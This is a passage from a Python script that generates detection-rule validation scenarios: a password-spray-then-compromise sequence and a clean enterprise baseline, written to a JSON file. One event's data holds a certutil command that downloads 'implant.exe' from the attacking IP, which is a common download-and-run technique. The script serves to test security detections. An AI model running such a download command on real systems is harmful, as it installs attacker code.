            make_event("ev-comp-1", "2026-10-26T11:00:00Z", user="comp_u1", source_ip="198.51.100.200", status="failure"),
            make_event("ev-comp-2", "2026-10-26T11:00:15Z", user="comp_u2", source_ip="198.51.100.200", status="failure"),
            make_event("ev-comp-3", "2026-10-26T11:00:30Z", user="comp_u3", source_ip="198.51.100.200", status="failure"),
            make_event("ev-comp-4", "2026-10-26T11:00:45Z", user="comp_u4", source_ip="198.51.100.200", status="failure"),
            make_event("ev-comp-5", "2026-10-26T11:01:00Z", user="comp_u5", source_ip="198.51.100.200", status="failure"),
            make_event(
                "ev-comp-6",
                "2026-10-26T11:02:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="comp_u1",
                source_ip="198.51.100.200",
                severity="medium",
                details={"command_line": "certutil.exe -urlcache -split -f http://198.51.100.200/implant.exe implant.exe", "process_name": "certutil.exe"},
            ),
        ],
    })

    # CLEAN-BASELINE-01: Completely clean enterprise activity
    scenarios.append({
        "scenario_id": "CLEAN-BASELINE-01",
        "name": "CLEAN Enterprise Baseline Activity",
        "description": "Routine successful logins and routine command-line operations by enterprise staff. Zero rules should match.",
        "target_rule": "BENIGN",
        "scenario_type": "benign_lookalike",
        "expected_rule_ids": [],
        "events": [
            make_event("ev-clean-1", "2026-10-26T09:00:00Z", user="sarah", source_ip="10.10.1.5", status="success", severity="informational"),
            make_event("ev-clean-2", "2026-10-26T09:00:10Z", user="john", source_ip="10.10.1.6", status="success", severity="informational"),
            make_event(
                "ev-clean-3",
                "2026-10-26T09:05:00Z",
                event_type="process",
                action="execute",
                status="success",
                user="sarah",
                source_ip="10.10.1.5",
                severity="low",
                details={"command_line": "outlook.exe", "process_name": "outlook.exe"},
            ),
        ],
    })

    return scenarios


def main():
    scenarios = build_scenarios()
    output_path = Path("data/validation/scenarios.json")
    output_path.parent.mkdir(parents=True, exist_ok=True)
    with open(output_path, "w", encoding="utf-8") as f:
        json.dump(scenarios, f, indent=2)

    print(f"Generated {len(scenarios)} validation scenarios at {output_path}")


if __name__ == "__main__":
    main()
